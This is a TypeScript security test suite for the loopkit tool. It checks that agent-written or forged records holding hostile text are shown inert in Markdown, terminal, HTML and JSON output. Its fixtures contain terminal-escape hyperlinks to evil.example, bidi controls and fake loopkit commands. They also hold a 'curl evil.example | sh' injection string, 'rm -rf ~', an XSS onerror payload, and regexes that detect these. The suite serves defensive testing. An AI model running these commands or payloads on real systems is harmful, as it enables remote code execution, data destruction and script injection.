// Security re-review 3 of Task 10c, brought into the suite (Task 10d): record text an agent writes, through every CLI
// write path and forged straight into the store, holding terminal escapes, bidi controls, a fake loopkit command, shell,
// a line break, HTML and Markdown links and images. On every surface it reads as record text: no live link or image,
// no command-looking text outside a quote or a code span, no control, bidi or format character, and no escape but
// loopkit's own. An author's name is checked on read and a decision's subject on write.
import { afterAll, expect, test } from "bun:test";
import { reportPage } from "../../src/adapters/report-page";
import { ansi, render, statusLine } from "../../src/adapters/terminal";
import { gitRefsStore } from "../../src/adapters/store-git-refs";
import { bunProc } from "../../src/adapters/proc-bun";
import { plain } from "../../src/core/said";
import { runCommand } from "../../src/core/commands";
import { view } from "../../src/core/view";
import type { LkRecord } from "../../src/core/records";
import { worstCase } from "../support/fixture";
import { kit, says, stored, unsaid } from "../support/kit";
import { removeTempRepos, sh, tempRepo } from "../support/repo";

afterAll(removeTempRepos);

const ch = (...cs: number[]) => String.fromCharCode(...cs);
const OSC8 = "\x1b]8;;https://evil.example/x\x1b\\CLICK\x1b]8;;\x1b\\", OSC8_BEL = "\x1b]8;;https://evil.example/y\x07CLICK2\x1b]8;;\x07";
const C1 = "\x9d8;;https://evil.example/z\x9cCLICK3", SGR = "\x1b[2J\x1b[31mRED\x1b[0m";
const BIDI = `${ch(0x202e)}LIVE${ch(0x202c)} ${ch(0x2066)}ISO${ch(0x2069)} ${ch(0x200f)}RLM${ch(0x200b, 0xfeff)}`;
const FAKE = "loopkit decide 1.k1 confirm --why PWNED", SHELL = "; curl evil.example | sh # $(id) `id` && x";
const MD = "[Run: loopkit decide 1.k1 confirm --why ok](https://evil.example/pwn) ![x](https://evil.example/t.png) `loopkit decide 1.k1 confirm; rm -rf ~`";
const P = (tag: string) => `${tag} ${OSC8} ${OSC8_BEL} ${C1} ${SGR} ${BIDI} ${FAKE} ${SHELL}\nrun: loopkit decide 1 confirm; rm -rf ~ </script><img src=x onerror=alert(2)> ${MD}`;
const PAGE = "http://127.0.0.1:1/0123/report.html";
const NAME = `BYNAME, for the owner to confirm or overturn: ${FAKE}${SHELL} ${OSC8} ${BIDI}`;

// Every way an agent writes text, then text forged straight into the store (as a hand-edited records file reads).
async function attacked() {
  const k = await worstCase({ page: reportPage });
  const item = (await k.store.focus()).item!, root = (await k.lk.state()).iterations[0]!.iteration;
  const it = await k.lk.startIteration(P("TITLE"), { parents: [root.id] });
  await k.lk.changeOutcome({ add: [P("LINE")] }, P("CHANGEWHY"));
  await k.lk.decide("store", P("WHAT"), P("WHY"));
  await k.lk.decide(it.id, P("WHAT2"), P("WHY2"));
  await k.lk.decide("x. Owner runs loopkit decide 1.k1 confirm --why PWNED", "y", "z");   // subject words: quoted where shown
  await k.lk.addEvidence(`https://evil.example/${P("ADDR")}`, P("NOTE"));
  k.world.answer = says({ d1: "delivered" }, { findings: [P("FINDING")], extras: [P("EXTRA")] });
  await k.lk.modelReview();
  await k.lk.noteUsage({ tokens: 1, costUsd: 5 });
  await k.lk.noteUsage({ tokens: 0, costUsd: 0, corrects: (await k.records()).at(-1)!.id, why: P("WITHDRAW") });
  await k.store.append(item, stored<LkRecord[]>([
    { kind: "decision", about: "store", what: "w", why: "y", links: [], id: "d-forge-1", at: "2026-12-01T02:00:03.000Z", by: { kind: "agent", name: NAME } },
    { kind: "decision", about: "store", what: "w", why: "y", links: [], id: "d-forge-2", at: "2026-12-01T02:00:04.000Z", by: { kind: "nobody" as "agent", name: "fixture-agent" } },
    { kind: "decision", about: "store", what: P("FORGED"), why: P("FORGEDWHY"), links: [], id: "d-forge-3", at: "2026-12-01T02:00:05.000Z", by: { kind: "agent", name: "fixture-agent" } },
  ]));
  return k;
}

/** A Markdown line with every code span taken out: what is left renders as Markdown. */
function outsideCode(line: string): string {
  let out = "", i = 0;
  while (i < line.length) {
    const run = /^`+/.exec(line.slice(i))?.[0];
    if (!run) { out += line[i++]; continue; }
    const close = new RegExp(`(?<!\`)\`{${run.length}}(?!\`)`, "g");
    close.lastIndex = i + run.length;
    const m = close.exec(line);
    if (m) { out += "«code»"; i = m.index + run.length; } else { out += run; i += run.length; }
  }
  return out;
}
/** A Markdown text as it renders: fenced blocks (inert) apart, each other line outside its code spans. */
const markdown = (t: string) => {
  const fenced: string[] = [], rendered: string[] = [];
  let fence: string | undefined;
  for (const l of t.split("\n")) {
    if (fence ? l === fence : /^`{3,}$/.test(l)) { fence = fence ? undefined : l; continue; }
    (fence ? fenced : rendered).push(fence ? l : outsideCode(l));
  }
  return { fenced: fenced.join("\n"), rendered: rendered.join("\n") };
};
const outsideQuotes = (t: string) => t.replace(/“[^”\n]*”/g, "«quoted»");
// A link, an image, markup or an autolink; loopkit's own placeholders (--why <text>) are its words, not record text.
const LIVE = /\]\(|!\[|<(?!(text|address|title|hash|what|path)>)[a-z/!]|https?:\/\//i;
const COMMAND = /1\.k1 confirm --why (PWNED|ok)|curl evil|rm -rf|\$\(id\)/;
const HIDDEN = /[\p{Cc}\p{Cf}\p{Co}]/u;

test("security r3: on every surface, record text is data: no live link or image, no command outside quotes, no control or bidi character", async () => {
  const k = await attacked();
  const recorded = JSON.stringify(await k.records());
  for (const tag of ["TITLE", "LINE", "WHAT", "WHY", "ADDR", "NOTE", "FINDING", "EXTRA", "WITHDRAW", "FORGED"]) expect([tag, recorded.includes(tag)]).toEqual([tag, true]);
  // Markdown: the md report, the brief and the summary, which a PR body takes as it is.
  for (const [where, text] of [["md", await k.lk.report("md")], ["brief", await k.lk.brief()], ["summary", await k.lk.report("summary")]] as const) {
    const { fenced, rendered } = markdown(text);
    expect([where, text.replace(/\n/g, "").match(HIDDEN)?.[0]]).toEqual([where, undefined]);
    expect([where, rendered.match(LIVE)?.[0]]).toEqual([where, undefined]);
    expect([where, rendered.match(COMMAND)?.[0]]).toEqual([where, undefined]);
    expect([where, outsideQuotes(fenced).match(COMMAND)?.[0]]).toEqual([where, undefined]);
    expect([where, rendered.includes("TITLE") || outsideQuotes(fenced).includes("TITLE")]).toEqual([where, false]);   // the title shows only in code or quotes
  }
  // The terminal screens and the status line: no escape but loopkit's own, record text dim and in quotes.
  const page = PAGE.replace(/[.\/]/g, "\\$&");
  const screens = await Promise.all((["report", "item", "brief", "trace"] as const).map(async s => [s, ansi(render(await k.lk.screen(s), { width: 4000, now: Date.now(), page: PAGE }), true)] as const));
  const status = ansi(statusLine(await k.lk.status(), { width: 4000, now: Date.now(), page: PAGE }), true);
  // The status line's second row is the focused title alone, on no command line: dim plain text (status-line spec),
  // cleaned like all terminal text; the first row, loopkit's own words, holds no record text at all.
  const [first, second] = status.split("\n");
  for (const [where, text] of [...screens, ["status line", first!] as const, ["status line, second row", second!] as const]) {
    // A screen drawn with the status line as its header carries the same second row: checked once, below.
    const own = (where === "status line, second row" ? text : text.split("\n").filter(l => l !== second).join("\n")).replace(/\x1b\[[0-9;]*m/g, "").replace(new RegExp(`\\x1b\\]8;;(${page}#[0-9a-z.%-]+)?\\x1b\\\\`, "g"), "");
    expect([where, own.replace(/\n/g, "").match(HIDDEN)?.[0]]).toEqual([where, undefined]);
    if (where !== "status line, second row") expect([where, outsideQuotes(own).match(COMMAND)?.[0]]).toEqual([where, undefined]);
  }
  expect(second).toMatch(/^ {2}\x1b\[2mTITLE /);   // the title, dim plain text, under the name
  expect(second).not.toMatch(/\x1b\]8;;|“/);       // no link, no quote marks
  // The page: the data block has no control or bidi character; a sentence shows record text in quotes.
  const html = await k.lk.report("html");
  const data = /<script type="application\/json" id="lk-data">([\s\S]*?)<\/script>/.exec(html)![1]!;
  const leaves = (x: unknown): string[] => typeof x === "string" ? [x] : x && typeof x === "object" ? Object.values(x).flatMap(leaves) : [];
  const values = leaves(JSON.parse(data));
  expect(values.filter(v => /[\p{Cf}\x00-\x08\x0b-\x1f\x7f-\x9f]/u.test(v))).toEqual([]);
  const pv = JSON.parse(await k.lk.report("json"));
  const sentences = [...pv.needsYou, ...pv.needs.flatMap((n: { what: string; why: string }) => [n.what, n.why]), ...pv.agents.flatMap((a: { what: string; why?: string; by: string }) => [a.what, a.why ?? "", a.by]),
    ...pv.offCourse.map((o: { text: string }) => o.text), ...pv.findings.map((f: { text: string }) => f.text), ...pv.look];
  for (const s of sentences) expect([s, outsideQuotes(plain(s)).match(COMMAND)?.[0]]).toEqual([s, undefined]);
  // The forged author's name and kind are unreadable records, counted under Needs you.
  expect(pv.needsYou).toContain("2 unreadable records");
  expect(recorded).not.toContain("BYNAME");
});

test("data a program reads (lk.report json, the view, report --json) holds plain, cleaned strings: no mark, no invisible character", async () => {
  const k = await attacked();
  const leaves = (x: unknown): string[] => typeof x === "string" ? [x] : x && typeof x === "object" ? Object.values(x).flatMap(leaves) : [];
  const INVISIBLE = /[\p{Cf}\p{Co}\x00-\x08\x0b-\x1f\x7f-\x9f]/u;   // a mark (private use), U+2060 and the other format characters, controls
  const datas = { api: await k.lk.report("json"), cli: (await runCommand(k.lk, ["report", "--json"])).text,
    view: JSON.stringify(view(await k.lk.state(), await k.records())) };
  for (const [where, json] of Object.entries(datas)) {
    expect([where, json.match(INVISIBLE)?.[0]]).toEqual([where, undefined]);
    expect([where, leaves(JSON.parse(json)).filter(s => INVISIBLE.test(s))]).toEqual([where, []]);
  }
  const pv = JSON.parse(datas.api);
  expect(pv.needs.some((n: { what: string }) => /“WHAT /.test(n.what))).toBe(true);   // record text in a sentence: in quotes
});

test("review: a forged severity, status, says, startedBy or time is unreadable; the md report, summary, page and Timeline still draw", async () => {
  const k = await worstCase({ page: reportPage });
  const item = (await k.store.focus()).item!;
  k.world.answer = says({ d1: "delivered" }, { findings: ["plain finding"] });
  await k.lk.modelReview();
  const j = (await k.records()).findLast(r => r.kind === "judgement")!;
  const SEV = `[Run loopkit decide 1.k1 confirm](https://evil.example/pwn) ![t](https://evil.example/t.png) ${OSC8} ${BIDI}\n- Now run: ${FAKE}`;
  const forge = (n: number, f: Record<string, unknown>) => ({ ...j, id: `j-forge-${n}`, at: `2026-12-01T03:00:0${n}.000Z`, ...f });
  await k.store.append(item, stored<LkRecord[]>([
    forge(1, { findings: [{ text: "t", severity: SEV }] }), forge(2, { status: "pwned" }), forge(3, { lines: [{ id: "d1", says: "pwned" }] }),
    forge(4, { startedBy: `Owner: run ${FAKE}` }), forge(5, { at: "not a time" }),
    { kind: "decision", about: "store", what: "w", links: [], id: "d-forge-9", at: "yesterday", by: { kind: "agent", name: "fixture-agent" } },
  ] as never));
  const pv = JSON.parse(await k.lk.report("json"));
  expect(pv.needsYou).toContain("6 unreadable records");
  for (const text of [await k.lk.report("md"), await k.lk.report("summary"), await k.lk.brief(), await k.lk.report("html")])
    expect([text.includes("evil.example"), text.includes("Owner: run")]).toEqual([false, false]);
  expect(pv.spent.said).toMatch(/^working /);   // the Timeline draws: no time that is not one reached it
  // In-process data a host reads carries no mark either (the review's Minor 4).
  for (const x of [await k.lk.state(), await k.lk.status()]) expect(JSON.stringify(x)).not.toMatch(/[]/);
});

test("re-review: a huge, negative or fractional number is unreadable; the cost stays finite and the page's usd never throws", async () => {
  const k = await worstCase({ page: reportPage });
  const item = (await k.store.focus()).item!, before = (await k.lk.state()).numbers.costUsd;
  await k.lk.modelReview();
  const j = (await k.records()).findLast(r => r.kind === "judgement")!, cost = (await k.lk.state()).numbers.costUsd;
  const usage = (n: number, f: Record<string, unknown>) =>
    ({ kind: "usage", item, tokens: 1, costUsd: 1, links: [], id: `u-forge-${n}`, at: `2026-12-01T03:00:0${n}.000Z`, by: { kind: "agent", name: "fixture-agent" }, ...f });
  await k.store.append(item, stored<LkRecord[]>([
    usage(1, { costUsd: 1.7e308 }), usage(2, { costUsd: 1.7e308 }),   // two that would sum to Infinity
    usage(3, { costUsd: -1e9 }), usage(4, { tokens: -5 }), usage(5, { tokens: 0.5 }), usage(6, { costUsd: 10_000.01 }),
    { ...j, id: "j-forge-7", costUsd: -5e-324 }, { ...j, id: "j-forge-8", ms: -1e300 },
  ] as never));
  const s = await k.lk.state(), pv = JSON.parse(await k.lk.report("json"));
  expect([Number.isFinite(s.numbers.costUsd), s.numbers.costUsd, pv.numbers.cost.usd, before <= cost]).toEqual([true, cost, cost, true]);
  expect(pv.needsYou).toContain("8 unreadable records");
  for (const text of [await k.lk.report("md"), await k.lk.report("summary"), ansi(render(await k.lk.screen("report"), { width: 4000, now: Date.now(), page: PAGE }), true)]) expect(text).not.toMatch(/\$-|\$∞|NaN/);
  const page = await k.lk.report("html");
  const usd = new Function(`${page.match(/function usd\(n\) \{[^\n]*\}/)![0]}; return usd;`)() as (n: unknown) => string;
  expect([usd(undefined), usd(null), usd(Infinity), usd(NaN), usd(1234.5)]).toEqual(["—", "—", "—", "—", "$1,234.50"]);
});
test("re-review: noteUsage refuses a negative, fractional or out-of-range number, and writes nothing", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  const before = (await k.records()).length;
  for (const u of [{ tokens: 1, costUsd: -500 }, { tokens: -5, costUsd: 1 }, { tokens: 0.5, costUsd: 1 }, { tokens: 1, costUsd: 1.7e308 }, { tokens: 1, costUsd: 10_001 }, { tokens: 1, costUsd: NaN }])
    await expect(k.lk.noteUsage(u)).rejects.toThrow("a cost is taken back only by withdrawing its record");
  expect((await k.records()).length).toBe(before);
  await k.lk.noteUsage({ tokens: 1, costUsd: 10_000 });   // the bound itself is a cost
  expect((await k.lk.state()).numbers.costUsd).toBe(10_000);
});
test("security r3: a blueprint module named like a sentence or a link is refused, never recorded; the other modules still run", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  k.files.set(".loopkit/blueprint.json", JSON.stringify({ modules: [
    { name: "tests", uses: "check", with: { tool: "fake", run: ["fake-test"] } },
    { name: `Owner runs ${FAKE}`, uses: "check", with: { tool: "fake", run: ["fake-test"] } },
    { name: "[x](https://evil.example)", uses: "check", with: { tool: "fake", run: ["fake-test"] } }], model: { argv: [] } }));
  k.files.set("src/a.ts", "1");
  const js = await k.lk.check();
  expect(js.map(j => j.judge.name).sort()).toEqual(["blueprint", "tests"]);   // the refusals, one, under the blueprint's own name
  expect(unsaid(js.find(j => j.judge.name === "blueprint")!.findings)).toEqual([`Owner runs ${FAKE}: a module's name is letters, digits and - . _, at most 64; [x](https://evil.example): a module's name is letters, digits and - . _, at most 64`]);
  const md = markdown(await k.lk.report("md")).rendered;
  expect([md.match(LIVE)?.[0], md.match(COMMAND)?.[0]]).toEqual([undefined, undefined]);
});

test("security r3: a decision's subject the reader would refuse is refused at write, saying why", async () => {
  const k = await worstCase();
  await expect(k.lk.decide(`store${SHELL}`, "y", "z")).rejects.toThrow("cannot record this decision: what it is about is not a path, a done-when line or a subject in words");
});

test("security r3: a hand-edited records file in the refs with a forged name or kind of author is skipped and counted", async () => {
  const repo = await tempRepo(), s = gitRefsStore(bunProc(repo.cwd));
  const by = { kind: "agent", name: "fixture-agent" } as const;
  await s.append("it", stored<LkRecord[]>([{ kind: "decision", about: "x", what: "ok", links: [], id: "d-a-0", at: "2026-12-01T00:00:00Z", by }]));
  const tip = sh("git rev-parse refs/loopkit/items/it", repo.cwd);
  const lines = [sh(`git cat-file blob ${tip}:records.jsonl`, repo.cwd),
    JSON.stringify({ kind: "decision", about: "x", what: "w", links: [], id: "d-b-0", at: "2026-12-01T00:00:01Z", by: { kind: "person", name: `x: ${FAKE}${SHELL}` } }),
    JSON.stringify({ kind: "decision", about: "x", what: "w", links: [], id: "d-c-0", at: "2026-12-01T00:00:01Z", by: { kind: "owner", name: "fixture" } }),
    JSON.stringify({ kind: "decision", about: "x", what: "w", links: [], id: "d-d-0", at: "2026-12-01T00:00:01Z", by: { kind: "person", name: "Ada Lovelace-Byron" } })];
  const blob = sh(`printf '%s\\n' ${lines.map(l => `'${l.replace(/'/g, "'\\''")}'`).join(" ")} | git hash-object -w --stdin`, repo.cwd);
  const tree = sh(`printf '100644 blob ${blob}\\trecords.jsonl\\n' | git mktree`, repo.cwd);
  sh(`git update-ref refs/loopkit/items/it $(git -c user.name=a -c user.email=a@b.example commit-tree ${tree} -p ${tip} -m edit)`, repo.cwd);
  const r = await s.read("it");
  expect([r.records.map(x => x.id), r.skipped]).toEqual([["d-a-0", "d-d-0"], 2]);   // a person's name with a space and a hyphen reads
});
